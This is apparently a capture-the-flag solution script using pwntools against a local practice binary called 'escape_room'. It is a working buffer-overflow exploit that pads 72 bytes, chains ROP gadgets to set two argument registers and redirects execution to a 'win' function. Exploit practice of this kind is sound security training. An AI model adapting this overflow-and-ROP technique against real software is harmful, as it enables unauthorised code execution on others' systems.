#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./escape_room', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis", "--"]

p = process(elf.path)

# gdb.attach(p)

OFFSET_TO_RIP = 64+8

gadget_rdi = 0x0000000000401287
gadget_rsi = 0x0000000000401289

p.recvuntil(b"keys?")

payload = flat(
    b"A"*OFFSET_TO_RIP,
    p64(0x000000000040101a),
    p64(gadget_rdi), p64(0xdeadbeef),
    p64(gadget_rsi), p64(0xcafebabe),
    p64(elf.sym["win"])
)

p.send(payload+b"\n")
p.interactive()

